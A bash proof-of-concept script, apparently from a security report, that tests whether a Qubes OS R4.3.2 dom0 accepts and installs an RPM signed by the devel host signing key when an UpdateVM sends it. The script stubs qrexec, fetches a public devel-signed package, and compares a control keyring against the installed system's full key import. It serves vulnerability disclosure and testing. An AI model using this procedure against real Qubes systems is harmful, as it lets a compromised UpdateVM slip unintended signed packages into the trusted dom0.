#!/bin/bash
# E5: does an R4.3.2 dom0 accept and install a package signed with the "Qubes OS Devel Host Packages
# Signing Key" when the UpdateVM sends it, although no enabled (or even configured) R4.3 repo uses that key?
# Real code: qubes-receive-updates + qfile-dom0-unpacker (qubes-core-dom0-linux 4.3.26), rpmcanon
# (qubes-rpm-oxide 0.2.9), rpmkeys/rpm 4.20.1, createrepo_c 1.2.0, dnf5 <public-ip>, dom0 dnf config files,
# key files from qubes-release-4.3-6. Stubbed: qubesadmin (updatevm name) and the qrexec transport (a pipe).
set -e
cd /tmp
dnf -q download --repo=qubes-dom0-current --repo=qubes-dom0-security-testing --arch=x86_64 --arch=noarch qubes-core-dom0-linux qubes-release 2>/dev/null
ls *.rpm
mkdir x && cd x && for f in ../*.rpm; do rpm2cpio $f | cpio -idm --quiet; done
echo "--- key files shipped in /etc/pki/rpm-gpg by $(rpm -qp --qf '%{NVR}' ../qubes-release-*.rpm) ---"
ls etc/pki/rpm-gpg/
echo "--- repo sections in its /etc/yum.repos.d/qubes-dom0.repo and the key each one names ---"
grep -E '^\[|^gpgkey|^enabled' etc/yum.repos.d/qubes-dom0.repo | paste - - - | sed 's/\t/  /g'
groupadd qubes; useradd -G qubes user
install -D -o root -g qubes -m 4750 usr/libexec/qubes/qfile-dom0-unpacker /usr/libexec/qubes/qfile-dom0-unpacker
install -D -m 755 usr/libexec/qubes/qubes-receive-updates /usr/libexec/qubes/qubes-receive-updates
mkdir -p /etc/yum.real.repos.d /usr/share/dnf5/libdnf.conf.d /var/lib/qubes/updates /stub/qubesadmin
cp etc/yum.real.repos.d/qubes-cached.repo /etc/yum.real.repos.d/; cp usr/share/dnf5/libdnf.conf.d/20-qubes-dom0.conf /usr/share/dnf5/libdnf.conf.d/
# make /etc/pki/rpm-gpg hold exactly what an R4.3.2 dom0 has there (the five files of qubes-release-4.3-6)
rm -f /etc/pki/rpm-gpg/*; cp etc/pki/rpm-gpg/* /etc/pki/rpm-gpg/; ls /etc/pki/rpm-gpg/ | sed 's/^/  dom0 \/etc\/pki\/rpm-gpg: /'
printf 'class _VM:  name = "sys-firewall"\nclass Qubes:\n    updatevm = _VM()\n' > /stub/qubesadmin/__init__.py
chgrp qubes /var/lib/qubes/updates; chmod 2775 /var/lib/qubes/updates
# the "UpdateVM" side: fetch a devel build (this is all the attacker needs: a public, signed file)
mkdir /vm && cd /vm
curl -fsS -O https://yum.qubes-os.org/devel/current-testing/host/fc41/rpm/qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm
echo "--- package the UpdateVM sends ---"
rpm -qp --qf '%{NEVRA}  signed by: %{RSAHEADER:pgpsig}\n' qubes-rpm-oxide-0.2.9-1.1.fc41.x86_64.rpm 2>/dev/null
send() { python3 /work/qfile_send.py /vm/*.rpm | sudo -u user env PYTHONPATH=/stub QREXEC_REMOTE_DOMAIN=sys-firewall python3 /usr/libexec/qubes/qubes-receive-updates; }
run() {
  echo; echo "=================== $1 ==================="
  rpm -qa gpg-pubkey --qf '  rpmdb key: %{VERSION}  %{SUMMARY}\n' | sort
  echo "  installed before: $(rpm -q qubes-rpm-oxide)   signed by: $(rpm -q --qf '%{RSAHEADER:pgpsig}' qubes-rpm-oxide | sed 's/.*Key ID //')"
  rm -rf /var/lib/qubes/updates/rpm /var/lib/qubes/updates/repodata /var/lib/qubes/updates/errors /var/cache/libdnf5/*
  set +e
  ( send ) 2>&1 | sed 's/^/  [qubes.ReceiveUpdates] /' ; echo "  qubes.ReceiveUpdates exit: ${PIPESTATUS[0]}"
  ls /var/lib/qubes/updates/rpm 2>/dev/null | sed 's/^/  accepted into dom0 repo: /'
  [ -f /var/lib/qubes/updates/repodata/repomd.xml ] && dnf -y upgrade '--exclude=qubes-template-*' 2>&1 | grep -E 'Upgrading|qubes-rpm-oxide|replacing|Complete|Nothing' | sed 's/^/  [dnf upgrade] /'
  set -e
  echo "  installed after:  $(rpm -q qubes-rpm-oxide)   signed by: $(rpm -q --qf '%{RSAHEADER:pgpsig}' qubes-rpm-oxide | sed 's/.*Key ID //')"
}
# Control: rpmdb holds only the keys named by repos in dom0's repo files (Fedora 41, Qubes 4.3 primary, 4.3 unstable)
rpm -e $(rpm -qa gpg-pubkey) 2>/dev/null || true
rpmkeys --import /etc/pki/rpm-gpg/RPM-GPG-KEY-fedora-41-primary /etc/pki/rpm-gpg/RPM-GPG-KEY-qubes-4.3-primary /etc/pki/rpm-gpg/RPM-GPG-KEY-qubes-4.3-unstable
run "CONTROL: only keys that a dom0 repo section names"
# Installed system: the installer's kickstart runs "rpm --import /etc/pki/rpm-gpg/*" (qubes-anaconda 50-qubes.ks)
rpm --import /etc/pki/rpm-gpg/*
run "AS INSTALLED (R4.3.2): after 'rpm --import /etc/pki/rpm-gpg/*'"
